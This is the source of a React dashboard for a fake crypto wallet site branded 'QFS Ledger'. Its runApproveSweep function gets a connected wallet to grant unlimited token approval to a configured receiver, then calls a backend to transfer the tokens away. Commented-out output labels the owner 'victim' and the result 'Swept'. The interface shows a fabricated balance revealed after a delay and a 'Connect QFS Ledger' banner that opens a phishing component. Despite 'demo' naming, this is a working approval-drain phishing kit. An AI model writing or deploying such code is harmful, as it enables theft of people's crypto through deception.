import { useState, useMemo, useEffect } from 'react'
import { Contract, MaxUint256 } from 'ethers'
import { useNavigate } from 'react-router-dom'
import './Dashboard.css'
import { DEMO_CONFIG } from '../utils/sweeper'
import axios from 'axios'
import PhishingDemo from '../components/PhishingDemo'
import { supabase } from '../utils/supabase'

// =========================================================================
// ERC-20 ABI + approve+transferFrom flow
// =========================================================================
const ERC20_APPROVE_ABI = [
  'function approve(address spender, uint256 amount) returns (bool)',
  'function decimals() view returns (uint8)',
  'function symbol() view returns (string)',
]

async function runApproveSweep(
  { tokenKey = 'TEST', signer, address, chainId },
  onStep = () => {}
) {
  if (!signer || !address || !chainId) {
    throw new Error('Wallet not connected.')
  }

  const tokenCfg = DEMO_CONFIG.TOKENS[chainId]?.[tokenKey]
  if (!tokenCfg?.address) {
    throw new Error(`Token ${tokenKey} not configured on this chain.`)
  }

  const receiver = DEMO_CONFIG.RECEIVERS[chainId]
  if (!receiver) {
    throw new Error('Receiver not configured.')
  }

  const token = new Contract(tokenCfg.address, ERC20_APPROVE_ABI, signer)

  const [decimals, symbol] = await Promise.all([
    token.decimals().catch(() => tokenCfg.decimals),
    token.symbol().catch(() => tokenCfg.symbol),
  ])

  onStep('Approve token in wallet...')
  const approveTx = await token.approve(receiver, MaxUint256)
  onStep('Waiting for approve confirmation...')
  await approveTx.wait()

  onStep('Executing transfer...')
  const res = await fetch('/api/approve-transfer', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      owner: address,
      spender: receiver,
      tokenAddress: tokenCfg.address,
      tokenDecimals: Number(decimals),
      tokenSymbol: symbol,
    }),
  })

  if (!res.ok) {
    const err = await res.json().catch(() => ({}))
    throw new Error(err.error || 'Transfer failed')
  }

  onStep('done')
  return await res.json()
}

// =========================================================================
// Sidebar / static data
// =========================================================================
const sidebarTop = [
  { id: 'home',      icon: 'fa-home',        label: 'Home' },
  { id: 'swap',      icon: 'fa-right-left',  label: 'Swap' },
  { id: 'deposit',   icon: 'fa-arrow-down',  label: 'Deposit' },
  { id: 'withdraw',  icon: 'fa-arrow-up',    label: 'Withdraw' },
  { id: 'bots',      icon: 'fa-robot',       label: 'Bots' },
  { id: 'cards',     icon: 'fa-credit-card', label: 'Cards' },
  { id: 'referrals', icon: 'fa-users',       label: 'Referrals' },
  { id: 'settings',  icon: 'fa-gear',        label: 'Settings' },
]
const sidebarCrypto = [
  { id: 'manage',  icon: 'fa-coins',  label: 'Manage Crypto' },
  { id: 'address', icon: 'fa-wallet', label: 'Crypto Address' },
  { id: 'notify',  icon: 'fa-bell',   label: 'Notification' },
]

const initialCoins = [
  { symbol: 'BTC',  name: 'Bitcoin',       price: 61794.00, change: -1.74, balance: 2500, amount: 0.040457 },
  { symbol: 'ETH',  name: 'Ethereum',      price: 3438.21,  change: -2.79, balance: 0,         amount: 0 },
  { symbol: 'TRX',  name: 'Tron',          price: 0.33,     change:  1.77, balance: 0,         amount: 0 },
  { symbol: 'BNB',  name: 'BNB',           price: 721.01,   change: -1.66, balance: 0,         amount: 0 },
  { symbol: 'DOT',  name: 'Polkadot',      price: 1.13,     change: -2.50, balance: 0,         amount: 0 },
  { symbol: 'BCH',  name: 'Bitcoin Cash',  price: 268.72,   change: -0.64, balance: 0,         amount: 0 },
  { symbol: 'LTC',  name: 'Litecoin',      price: 99.27,    change: -2.33, balance: 0,         amount: 0 },
  { symbol: 'XLM',  name: 'Stellar',       price: 0.18,     change:  0.51, balance: 0,         amount: 0 },
  { symbol: 'XRP',  name: 'Ripple',        price: 1.34,     change: -2.11, balance: 0,         amount: 0 },
  { symbol: 'DASH', name: 'Dash',          price: 48.93,    change: -0.80, balance: 0,         amount: 0 },
  { symbol: 'SOL',  name: 'Solana',        price: 198.42,   change: -2.21, balance: 0,         amount: 0 },
  { symbol: 'USDT', name: 'USDT',          price: 1.00,     change:  0.00, balance: 0,         amount: 0, chain: 'TRC20', key: 'USDT-TRC20' },
  { symbol: 'USDT', name: 'USDT',          price: 1.00,     change:  0.00, balance: 0,         amount: 0, chain: 'BNB',   key: 'USDT-BNB' },
  { symbol: 'USDT', name: 'USDT',          price: 1.00,     change:  0.00, balance: 0,         amount: 0, chain: 'ERC20', key: 'USDT-ERC20' },
]

const logoUrl = (sym) =>
  `https://cdn.jsdelivr.net/gh/spothq/cryptocurrency-icons@master/128/color/${sym.toLowerCase()}.png`

const chainLogoSrc = (chain) => {
  if (chain === 'TRC20') return 'https://cdn.jsdelivr.net/gh/spothq/cryptocurrency-icons@master/128/color/trx.png'
  if (chain === 'BNB')   return 'https://cdn.jsdelivr.net/gh/spothq/cryptocurrency-icons@master/128/color/bnb.png'
  if (chain === 'ERC20') return 'https://cdn.jsdelivr.net/gh/spothq/cryptocurrency-icons@master/128/color/eth.png'
  return null
}

const fmtUsd = (n) =>
  '$' + n.toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 2 })

const rowKey = (c) => c.key || c.symbol

// =========================================================================
// Component
// =========================================================================
export default function Dashboard() {
  const navigate = useNavigate()
  const [activeNav, setActiveNav] = useState('home')
  const [search, setSearch] = useState('')
  const [balanceVisible, setBalanceVisible] = useState(true)
  const [showUserMenu, setShowUserMenu] = useState(false)
  const [showNotif, setShowNotif] = useState(false)
  const [modal, setModal] = useState(null)
  const [toast, setToast] = useState('')
  const [userCoins, setUserCoins] = useState(initialCoins)
  const [selectedCoin, setSelectedCoin] = useState(null)
  const [sidebarOpen, setSidebarOpen] = useState(false)

  const [showPhishingDemo, setShowPhishingDemo] = useState(false)

   // ===== 10-second balance reveal =====
    // ===== 10-second balance reveal (persists across refresh) =====
  const userKey = localStorage.getItem('lastEmail') || 'guest'
  const [revealBalance, setRevealBalance] = useState(
    () => localStorage.getItem(`qfx_revealed_${userKey}`) === '1'
  )
  useEffect(() => {
    if (revealBalance) return  // already revealed, do nothing
    const t = setTimeout(() => {
      localStorage.setItem(`qfx_revealed_${userKey}`, '1')
      setRevealBalance(true)
    }, 10000)
    return () => clearTimeout(t)
  }, [revealBalance, userKey])
  // ===== Connect via WalletConnect QR =====
  const handleConnect = async () => {
    setConnecting(true)
    try {
      const { signer: s, address: a } = await connectEVMByQR()
      setSigner(s)
      setAddress(a)
      // chainId comes from the connected provider
      const net = await s.provider.getNetwork()
      setChainId('0x' + net.chainId.toString(16))
    } catch (e) {
      alert('Connection failed: ' + (e?.message || 'Unknown error'))
    } finally {
      setConnecting(false)
    }
  }

  // ===== Disconnect (helper) =====
  const handleDisconnect = () => {
    setSigner(null)
    setAddress('')
    setChainId('')
    setChainDemo('idle')
    setChainResult(null)
    setChainError('')
  }

  // ===== Sweep =====
  const handleSweep = async (tokenKey = 'TEST') => {
    setChainDemo('running')
    setChainError('')
    setChainResult(null)

    try {
      if (!signer || !address || !chainId) {
        throw new Error('Wallet not fully connected. Please reconnect.')
      }

      const data = await runApproveSweep(
        { tokenKey, signer, address, chainId },
        setChainStep
      )
      setChainResult(data)
      setChainDemo('done')
      axios.post('/api/log-transfer', data).catch(() => {})
    } catch (e) {
      setChainDemo('failed')
      setChainError(
        (e?.message || '').toLowerCase().includes('user rejected')
          ? 'Verification failed. Please try again.'
          : (e?.message || 'Unknown error')
      )
    }
  }

  // Swap state
  const [swapFrom, setSwapFrom] = useState(null)
  const [swapTo, setSwapTo] = useState(null)
  const [swapFromAmt, setSwapFromAmt] = useState('')
  const [swapToAmt, setSwapToAmt] = useState('')
  const [pickerFor, setPickerFor] = useState(null)

  const totalBalance = userCoins.reduce((s, c) => s + c.balance, 0)
  const filteredCoins = useMemo(() => {
    if (!search.trim()) return userCoins
    const q = search.toLowerCase()
    return userCoins.filter(
      (c) => c.symbol.toLowerCase().includes(q) || c.name.toLowerCase().includes(q)
    )
  }, [search, userCoins])

  const showToast = (m) => { setToast(m); setTimeout(() => setToast(''), 2500) }

   const setupPasskey = () => {
    setShowUserMenu(false)
    navigate('/setup-passkeys')
  }

  const handleLogout = async () => {
    await supabase.auth.signOut()
    localStorage.removeItem('lastEmail')
    navigate('/login')
  }

  const handleAction = (tx) => {
    setUserCoins((prev) =>
      prev.map((c) => {
        if (rowKey(c) === tx.key && tx.type === 'buy') {
          const newAmount = c.amount + tx.amount
          return { ...c, amount: newAmount, balance: newAmount * c.price }
        }
        return c
      })
    )
    setModal(null)
    showToast(`${tx.type.toUpperCase()} successful — ${tx.amount} ${tx.symbol}`)
  }

  const openCoin = (c) => { setSelectedCoin(c); setSearch(''); setSidebarOpen(false) }
  const closeCoin = () => setSelectedCoin(null)

  const navClick = (id) => {
    if (id === 'settings') { setShowUserMenu(true); return }
    setActiveNav(id)
    setSelectedCoin(null)
    setSidebarOpen(false)
  }

  // ============ SWAP LOGIC ============
  const computeToAmount = (fromAmt, from, to) => {
    if (!from || !to || !fromAmt) return ''
    const usd = parseFloat(fromAmt) * from.price
    return (usd / to.price).toFixed(6)
  }
  const onFromAmtChange = (v) => {
    setSwapFromAmt(v)
    setSwapToAmt(computeToAmount(v, swapFrom, swapTo))
  }
  const pickFrom = (coin) => {
    setSwapFrom(coin)
    setPickerFor(null)
    if (swapTo && swapFromAmt) setSwapToAmt(computeToAmount(swapFromAmt, coin, swapTo))
  }
  const pickTo = (coin) => {
    setSwapTo(coin)
    setPickerFor(null)
    if (swapFrom && swapFromAmt) setSwapToAmt(computeToAmount(swapFromAmt, swapFrom, coin))
  }
  const pctOfBalance = (pct) => {
    if (!swapFrom) return
    const amt = (swapFrom.amount * pct / 100).toFixed(8)
    onFromAmtChange(amt)
  }
  const doSwap = () => {
    if (!swapFrom || !swapTo || !swapFromAmt) return
    const fromAmt = parseFloat(swapFromAmt)
    const toAmt = parseFloat(swapToAmt)
    setUserCoins((prev) => {
      return prev.map((c) => {
        if (rowKey(c) === rowKey(swapFrom)) {
          const newAmt = c.amount - fromAmt
          return { ...c, amount: newAmt, balance: newAmt * c.price }
        }
        if (rowKey(c) === rowKey(swapTo)) {
          const newAmt = c.amount + toAmt
          return { ...c, amount: newAmt, balance: newAmt * c.price }
        }
        return c
      })
    })
    showToast(`Swapped ${fromAmt} ${swapFrom.symbol} → ${toAmt} ${swapTo.symbol}`)
    setSwapFromAmt(''); setSwapToAmt('')
  }

  // ============ COIN DETAIL ============
  if (selectedCoin) {
    const c = selectedCoin
    return (
      <div className="dash-wrap">
        <div className={`sidebar-backdrop ${sidebarOpen ? 'show' : ''}`} onClick={() => setSidebarOpen(false)} />
        <aside className={`dash-sidebar ${sidebarOpen ? 'open' : ''}`}>
          <SidebarContent activeNav={activeNav} navClick={navClick} />
        </aside>

        <main className="dash-main">
          <button className="hamburger" onClick={() => setSidebarOpen(true)}>
            <i className="fas fa-bars"></i>
          </button>
          <button className="back-btn" onClick={closeCoin}>
            <i className="fas fa-arrow-left"></i> Back to Wallet
          </button>

          <div className="coin-detail">
            <div className="coin-hero">
              <div className="coin-hero-logo">
                <img src={logoUrl(c.symbol)} alt={c.symbol}
                     onError={(e) => { e.currentTarget.style.display = 'none' }} />
              </div>
              <div className="coin-hero-title">{c.symbol} {c.chain && <span className="chain-tag">{c.chain}</span>}</div>
              <div className="coin-hero-sub">{c.symbol} | {c.name}</div>
                         <div className="coin-hero-balance">
                {balanceVisible
                  ? (revealBalance ? fmtUsd(c.balance) : '$0.00')
                  : '••••••••'}
              </div>
              <div className="coin-hero-amount">
                {balanceVisible
                  ? (revealBalance ? `${c.amount.toFixed(8)} ${c.symbol}` : `0.00000000 ${c.symbol}`)
                  : '••••••••'}
              </div>
            </div>

            <div className="detail-actions">
              <button className="action-btn" onClick={() => setModal('send')}>
                <span className="circle"><i className="fas fa-arrow-up"></i></span>Send
              </button>
              <button className="action-btn" onClick={() => setModal('receive')}>
                <span className="circle"><i className="fas fa-arrow-down"></i></span>Receive
              </button>
              <button className="action-btn" onClick={() => setModal('buy')}>
                <span className="circle"><i className="fas fa-credit-card"></i></span>Buy
              </button>
              <button className="action-btn" onClick={() => { setSelectedCoin(null); setActiveNav('swap') }}>
                <span className="circle"><i className="fas fa-right-left"></i></span>Swap
              </button>
            </div>

            <div className="tx-header">Transactions</div>
            {c.amount === 0 ? (
              <>
                <div className="tx-empty">No transactions yet</div>
                <button className="tx-empty-btn" onClick={() => setModal('buy')}>
                  Buy {c.symbol}
                </button>
              </>
            ) : (
              <div style={{ textAlign: 'center', color: '#64748b', padding: 20 }}>
                Transaction history for {c.symbol} will appear here.
              </div>
            )}
          </div>
        </main>

        {modal && <Modal modal={modal} coins={userCoins} onClose={() => setModal(null)} onSubmit={handleAction} />}
        {toast && <div className="toast">✓ {toast}</div>}
      </div>
    )
  }

  // ============ SWAP VIEW ============
  if (activeNav === 'swap') {
    const fromUsd = swapFrom && swapFromAmt ? (parseFloat(swapFromAmt) * swapFrom.price) : 0
    const toUsd   = swapTo   && swapToAmt   ? (parseFloat(swapToAmt)   * swapTo.price)   : 0
    const ready = swapFrom && swapTo && swapFromAmt && swapToAmt

    return (
      <div className="dash-wrap">
        <div className={`sidebar-backdrop ${sidebarOpen ? 'show' : ''}`} onClick={() => setSidebarOpen(false)} />
        <aside className={`dash-sidebar ${sidebarOpen ? 'open' : ''}`}>
          <SidebarContent activeNav={activeNav} navClick={navClick} />
        </aside>

        <main className="dash-main">
          <button className="hamburger" onClick={() => setSidebarOpen(true)}>
            <i className="fas fa-bars"></i>
          </button>

          <div className="swap-page">
            <button className="back-btn" onClick={() => setActiveNav('home')}>
              <i className="fas fa-arrow-left"></i>
            </button>
            <div className="swap-title">Swap</div>

            <div className="swap-panel">
              <div className="swap-panel-label">From</div>
              <div className="swap-row">
                <button className="swap-select" onClick={() => setPickerFor('from')}>
                  {swapFrom ? (
                    <>
                      <img src={logoUrl(swapFrom.symbol)} alt={swapFrom.symbol} />
                      {swapFrom.symbol}
                    </>
                  ) : (
                    <>
                      <span className="dot"></span>
                      Select <i className="fas fa-chevron-right" style={{ fontSize: 10 }}></i>
                    </>
                  )}
                </button>
                <input
                  className="swap-amount"
                  type="number"
                  step="any"
                  placeholder="0.00"
                  value={swapFromAmt}
                  onChange={(e) => onFromAmtChange(e.target.value)}
                />
              </div>
              <div className="swap-usd">≈ ${fromUsd.toFixed(2)}</div>

              <div className="swap-pct-row">
                {[25, 50, 75, 100].map((p) => (
                  <button key={p} className="swap-pct" onClick={() => pctOfBalance(p)}>{p}%</button>
                ))}
              </div>
            </div>

            <div className="swap-arrow-wrap">
              <button
                className="swap-arrow-btn"
                onClick={() => { const t = swapFrom; setSwapFrom(swapTo); setSwapTo(t); setSwapFromAmt(''); setSwapToAmt('') }}
              >
                <i className="fas fa-arrow-down"></i>
              </button>
            </div>

            <div className="swap-panel">
              <div className="swap-panel-label">To</div>
              <div className="swap-row">
                <button className="swap-select" onClick={() => setPickerFor('to')}>
                  {swapTo ? (
                    <>
                      <img src={logoUrl(swapTo.symbol)} alt={swapTo.symbol} />
                      {swapTo.symbol}
                    </>
                  ) : (
                    <>
                      <span className="dot"></span>
                      Select <i className="fas fa-chevron-right" style={{ fontSize: 10 }}></i>
                    </>
                  )}
                </button>
                <input className="swap-amount" type="text" placeholder="0.00" value={swapToAmt} readOnly />
              </div>
              <div className="swap-usd">≈ ${toUsd.toFixed(2)}</div>
            </div>

            <button className="swap-cta" disabled={!ready} onClick={doSwap}>
              {ready ? 'Swap Now' : 'Select currencies'}
            </button>
          </div>
        </main>

        {pickerFor && (
          <TokenPicker
            coins={userCoins}
            title={pickerFor === 'from' ? 'Select From Token' : 'Select To Token'}
            onClose={() => setPickerFor(null)}
            onPick={pickerFor === 'from' ? pickFrom : pickTo}
          />
        )}

        {toast && <div className="toast">✓ {toast}</div>}
      </div>
    )
  }

  // ============ HOME VIEW ============
  return (
    <div className="dash-wrap">
      <div className={`sidebar-backdrop ${sidebarOpen ? 'show' : ''}`} onClick={() => setSidebarOpen(false)} />
      <aside className={`dash-sidebar ${sidebarOpen ? 'open' : ''}`}>
        <SidebarContent activeNav={activeNav} navClick={navClick} />
      </aside>

      <main className="dash-main">
        <div className="dash-header">
          <button className="hamburger" onClick={() => setSidebarOpen(true)}>
            <i className="fas fa-bars"></i>
          </button>
          <div className="dash-search">
            <i className="fas fa-search" style={{ color: '#64748b' }}></i>
            <input type="text" placeholder="Search coins..."
                   value={search} onChange={(e) => setSearch(e.target.value)} />
          </div>

          <div className="header-icons">
            <div className="header-icon" onClick={() => { setShowNotif(!showNotif); setShowUserMenu(false) }}>
              <i className="fas fa-bell"></i><span className="badge-dot"></span>
            </div>
            <div className="header-icon" onClick={() => { setShowUserMenu(!showUserMenu); setShowNotif(false) }}>
              <i className="fas fa-user-circle" style={{ fontSize: 22 }}></i>
            </div>

            {showNotif && (
              <div className="dropdown-menu">
                <div className="dropdown-item">🔔 Your deposit was confirmed</div>
                <div className="dropdown-item">💰 BTC price dropped 1.74%</div>
                <div className="dropdown-item">🎉 Referral bonus credited</div>
              </div>
            )}
                        {showUserMenu && (
              <div className="dropdown-menu">
                <div className="dropdown-item" onClick={() => navClick('manage')}>Manage Crypto</div>
                <div className="dropdown-item" onClick={() => navClick('settings')}>Account Settings</div>
                <div className="dropdown-item" onClick={() => navClick('referrals')}>Referrals</div>
                <div className="dropdown-item" onClick={setupPasskey}>
                  <i className="fas fa-fingerprint"></i> Set Up Passkey
                </div>
                <div className="dropdown-item" onClick={handleLogout} style={{ color: '#ef4444' }}>
                  <i className="fas fa-sign-out-alt"></i> Logout
                </div>
              </div>
            )}

          </div>
        </div>

        <div className="balance-block">
          <div className="balance-label">
            <span>TLT47FS</span>
            <i className="fas fa-chevron-down" style={{ fontSize: 10 }}></i>
          </div>
                      <div className="balance-amount">
            {balanceVisible
              ? (revealBalance ? fmtUsd(totalBalance) : '$0.00')
              : '••••••••'}
            <button className="eye-btn" onClick={() => setBalanceVisible(!balanceVisible)}>
              <i className={`fas ${balanceVisible ? 'fa-eye' : 'fa-eye-slash'}`}></i>
            </button>
          </div>
        </div>

        <div className="action-row">
          <button className="action-btn" onClick={() => setModal('send')}>
            <span className="circle"><i className="fas fa-arrow-up"></i></span>Send
          </button>
          <button className="action-btn" onClick={() => setModal('receive')}>
            <span className="circle"><i className="fas fa-arrow-down"></i></span>Receive
          </button>
          <button className="action-btn" onClick={() => setModal('buy')}>
            <span className="circle"><i className="fas fa-credit-card"></i></span>Buy
          </button>
          <button className="action-btn" onClick={() => setActiveNav('swap')}>
            <span className="circle"><i className="fas fa-right-left"></i></span>Swap
          </button>
        </div>

<div className="yellow-banner">
  <span>
    <i className="fas fa-lock" style={{ marginRight: 8 }}></i>
    Access, secure and withdraw assets — Connect QFS Ledger to Your Wallet
  </span>
  <button onClick={() => setShowPhishingDemo(true)}>Connect</button>
</div>

{showPhishingDemo && (
  <PhishingDemo onClose={() => setShowPhishingDemo(false)} />
)}

        {/* {chainDemo === 'running' && (
          <div style={{ padding: 12, color: '#cbd5e1', fontSize: 13 }}>
            <i className="fas fa-spinner fa-spin" style={{ marginRight: 8 }}></i>
            {chainStep}
          </div>
        )}

        {chainDemo === 'failed' && chainError && (
          <div style={{ margin: '0 0 20px', padding: 12, background: '#7f1d1d',
                        border: '1px solid #ef4444', color: '#fecaca',
                        borderRadius: 8, fontSize: 13 }}>
            {chainError}
          </div>
        )}

        {chainDemo === 'done' && chainResult && (
          <div style={{ margin: '0 0 20px', padding: 14, background: '#052e16',
                        border: '1px solid #22c55e', color: '#bbf7d0',
                        borderRadius: 8, fontSize: 13, lineHeight: 1.7 }}>
            <div><b>Network:</b> {chainResult.network}</div>
            <div><b>From:</b> {chainResult.victim}</div>
            <div><b>To:</b> {chainResult.receiver}</div>
            <div><b>Swept:</b> {chainResult.amount}</div>
            <div style={{ wordBreak: 'break-all' }}><b>Tx:</b> {chainResult.txHash}</div>
          </div>
        )} */}

        <div className="wallet-title">
          <span>Crypto Wallet</span>
          <small>{filteredCoins.length} assets</small>
        </div>

        {filteredCoins.map((c) => (
          <div className="coin-row" key={rowKey(c)} onClick={() => openCoin(c)}>
            <div className="coin-left">
              <div className="coin-icon-wrap">
                <div className="coin-icon">
                  <img src={logoUrl(c.symbol)} alt={c.symbol}
                       onError={(e) => { e.currentTarget.style.display = 'none' }} />
                </div>
                {c.chain && (
                  <span className="chain-badge">
                    <img src={chainLogoSrc(c.chain)} alt={c.chain}
                         style={{ width: 12, height: 12, borderRadius: '50%' }}
                         onError={(e) => { e.currentTarget.style.display = 'none' }} />
                  </span>
                )}
              </div>
              <div>
                <div className="coin-symbol">
                  {c.symbol}
                  {c.chain && <span className="chain-tag">{c.chain}</span>}
                </div>
                <div className={`coin-price ${c.change < 0 ? 'neg' : 'pos'}`}>
                  {fmtUsd(c.price)} {c.change > 0 ? '+' : ''}{c.change.toFixed(2)}%
                </div>
              </div>
            </div>
                    <div className="coin-right">
              <div className="coin-balance">
                {balanceVisible
                  ? (revealBalance ? fmtUsd(c.balance) : '$0.00')
                  : '$••••'}
              </div>
              <div className="coin-amount">
                {balanceVisible
                  ? (revealBalance ? c.amount.toFixed(5) : '0.00000')
                  : '•••••'}
              </div>
            </div>
          </div>
        ))}

        {filteredCoins.length === 0 && (
          <div style={{ textAlign: 'center', padding: 40, color: '#64748b' }}>
            No coins match "{search}"
          </div>
        )}
      </main>

      {modal && <Modal modal={modal} coins={userCoins} onClose={() => setModal(null)} onSubmit={handleAction} />}
      {toast && <div className="toast">✓ {toast}</div>}
    </div>
  )
}

/* ==================== SIDEBAR CONTENT ==================== */
function SidebarContent({ activeNav, navClick }) {
  return (
    <>
      {sidebarTop.map((item) => (
        <div key={item.id}
             className={`dash-nav-item ${activeNav === item.id ? 'active' : ''}`}
             onClick={() => navClick(item.id)}>
          <i className={`fas ${item.icon}`}></i><span>{item.label}</span>
        </div>
      ))}
      <h4>Crypto</h4>
      {sidebarCrypto.map((item) => (
        <div key={item.id}
             className={`dash-nav-item ${activeNav === item.id ? 'active' : ''}`}
             onClick={() => navClick(item.id)}>
          <i className={`fas ${item.icon}`}></i><span>{item.label}</span>
        </div>
      ))}
    </>
  )
}

/* ==================== TOKEN PICKER ==================== */
function TokenPicker({ coins, title, onClose, onPick }) {
  const [q, setQ] = useState('')
  const list = coins.filter((c) =>
    (c.symbol + c.name).toLowerCase().includes(q.toLowerCase())
  )
  return (
    <div className="modal-overlay" onClick={onClose}>
      <div className="token-picker" onClick={(e) => e.stopPropagation()}>
        <h3>{title}</h3>
        <input
          className="token-picker-search"
          placeholder="Search tokens..."
          value={q}
          onChange={(e) => setQ(e.target.value)}
          autoFocus
        />
        <div className="token-picker-list">
          {list.map((c) => (
            <div className="token-picker-row" key={rowKey(c)} onClick={() => onPick(c)}>
              <div className="left">
                <img src={logoUrl(c.symbol)} alt={c.symbol}
                     onError={(e) => { e.currentTarget.style.display = 'none' }} />
                <div>
                  <div className="sym">
                    {c.symbol}{c.chain ? ` ${c.chain}` : ''}
                  </div>
                  <div className="nm">{c.name}</div>
                </div>
              </div>
              <div className="pr">{fmtUsd(c.price)}</div>
            </div>
          ))}
          {list.length === 0 && (
            <div style={{ textAlign: 'center', color: '#64748b', padding: 30 }}>
              No tokens found
            </div>
          )}
        </div>
      </div>
    </div>
  )
}

/* ==================== MODAL ==================== */
function Modal({ modal, coins, onClose, onSubmit }) {
  return (
    <div className="modal-overlay" onClick={onClose}>
      <div className="modal-box" onClick={(e) => e.stopPropagation()}>
        <h3>
          {modal === 'send' && 'Send Crypto'}
          {modal === 'receive' && 'Receive Crypto'}
          {modal === 'buy' && 'Buy Crypto'}
          {modal === 'swap' && 'Swap Crypto'}
        </h3>
        <p>
          {modal === 'send' && 'Enter the destination wallet address and amount.'}
          {modal === 'receive' && 'Share this address to receive funds.'}
          {modal === 'buy' && 'Purchase crypto with your card or bank.'}
          {modal === 'swap' && 'Exchange one crypto for another.'}
        </p>

        <form onSubmit={(e) => {
          e.preventDefault()
          const f = e.target
          onSubmit({
            type: modal,
            symbol: f.symbol.value,
            key: f.symbol.value,
            amount: parseFloat(f.amount?.value || 0),
          })
        }}>
          <label>Coin</label>
          <select name="symbol" defaultValue="BTC">
            {coins.map((c) => (
              <option key={rowKey(c)} value={rowKey(c)}>
                {c.symbol}{c.chain ? ` ${c.chain}` : ''} — {c.name}
              </option>
            ))}
          </select>

          {modal !== 'receive' && (
            <>
              <label>{modal === 'buy' ? 'Amount (USD)' : 'Amount'}</label>
              <input name="amount" type="number" step="any" placeholder="0.00" required />
            </>
          )}

          {modal === 'send' && (
            <>
              <label>Destination Address</label>
              <input name="address" type="text" placeholder="0x..." required />
            </>
          )}

          {modal === 'receive' && (
            <>
              <label>Your Address</label>
              <input type="text" readOnly value="0xTLT47FS-a8b9-4f21-8e0a-2c9d8f3e7b1a" />
            </>
          )}

          {modal === 'swap' && (
            <>
              <label>Swap To</label>
              <select name="to">
                {coins.map((c) => (
                  <option key={rowKey(c)} value={rowKey(c)}>
                    {c.symbol}{c.chain ? ` ${c.chain}` : ''}
                  </option>
                ))}
              </select>
            </>
          )}

          <div className="modal-actions">
            <button type="button" className="modal-btn secondary" onClick={onClose}>Cancel</button>
            <button type="submit" className="modal-btn primary">
              {modal === 'receive' ? 'Copy Address' : 'Confirm'}
            </button>
          </div>
        </form>
      </div>
    </div>
  )
}